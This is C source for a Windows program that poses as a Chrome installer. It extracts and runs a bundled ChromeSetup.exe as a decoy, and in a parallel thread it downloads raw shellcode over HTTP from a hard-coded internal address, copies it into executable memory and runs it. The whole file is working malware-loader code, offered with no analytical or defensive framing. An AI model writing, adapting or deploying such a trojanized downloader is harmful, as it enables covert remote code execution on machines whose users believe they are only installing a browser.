#include <windows.h>
#include <wininet.h>
#include <stdio.h>

#pragma comment(lib, "wininet.lib")

#define IDR_CHROME 101

// Thread 1: Downloads raw .bin shellcode from a domain over HTTP and executes it in memory
DWORD WINAPI RemotePayloadThread(LPVOID lpParam) {
    const wchar_t* szUrl = (const wchar_t*)lpParam;

    HINTERNET hInternet = InternetOpenW(L"Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return 1;

    // Use HTTP connection flags instead of secure flags
    HINTERNET hConnect = InternetOpenUrlW(hInternet, szUrl, NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (!hConnect) {
        DWORD err = GetLastError();
        printf("InternetOpenUrlW failed with error: %lu\n", err);
        InternetCloseHandle(hInternet);
        return 1;
    }

    DWORD bufferSize = 1024 * 64; 
    LPBYTE shellcodeBuffer = (LPBYTE)LocalAlloc(LPTR, bufferSize);
    DWORD totalBytesRead = 0;
    DWORD bytesRead = 0;

    while (InternetReadFile(hConnect, shellcodeBuffer + totalBytesRead, bufferSize - totalBytesRead, &bytesRead) && bytesRead > 0) {
        totalBytesRead += bytesRead;
        if (totalBytesRead >= bufferSize) {
            bufferSize *= 2;
            shellcodeBuffer = (LPBYTE)LocalReAlloc(shellcodeBuffer, bufferSize, LMEM_MOVEABLE | LMEM_ZEROINIT);
        }
    }

    InternetCloseHandle(hConnect);
    InternetCloseHandle(hInternet);

    if (totalBytesRead == 0) {
        LocalFree(shellcodeBuffer);
        return 1;
    }

    // Allocate executable memory for the raw shellcode bytes
    LPVOID mem = VirtualAlloc(NULL, totalBytesRead, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (mem != NULL) {
        RtlMoveMemory(mem, shellcodeBuffer, totalBytesRead);
        
        // Execute the raw shellcode in memory via a new thread
        HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
        if (hThread) {
            WaitForSingleObject(hThread, INFINITE);
            CloseHandle(hThread);
        }
    }

    LocalFree(shellcodeBuffer);
    return 0;
}

// Thread 2: Extracts and launches the real Chrome installer from local resources
DWORD WINAPI ChromeInstallerThread(LPVOID lpParam) {
    HRSRC hRes = FindResource(NULL, MAKEINTRESOURCE(IDR_CHROME), RT_RCDATA);
    if (!hRes) return 1;
    
    HGLOBAL hData = LoadResource(NULL, hRes);
    if (!hData) return 1;
    
    LPVOID pData = LockResource(hData);
    DWORD dwSize = SizeofResource(NULL, hRes);
    if (pData == NULL || dwSize == 0) return 1;

    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);
    strcat(tempPath, "ChromeSetup.exe");

    HANDLE hFile = CreateFileA(tempPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        DWORD written;
        WriteFile(hFile, pData, dwSize, &written, NULL);
        CloseHandle(hFile);

        STARTUPINFOA si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        ZeroMemory(&pi, sizeof(pi));
        
        if (CreateProcessA(tempPath, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }

    return 0;
}

int main() {
    // Pointing to your Python HTTP server on port 80
    const wchar_t* remoteUrl = L"http://192.168.100.16/shellc.bin";

    HANDLE hThreads[2];
    
    // Launch both asynchronous tasks concurrently
    hThreads[0] = CreateThread(NULL, 0, RemotePayloadThread, (LPVOID)remoteUrl, 0, NULL);
    hThreads[1] = CreateThread(NULL, 0, ChromeInstallerThread, NULL, 0, NULL);

    // Keep the main process running until both threads finish execution
    WaitForMultipleObjects(2, hThreads, TRUE, INFINITE);

    CloseHandle(hThreads[0]);
    CloseHandle(hThreads[1]);

    return 0;
}
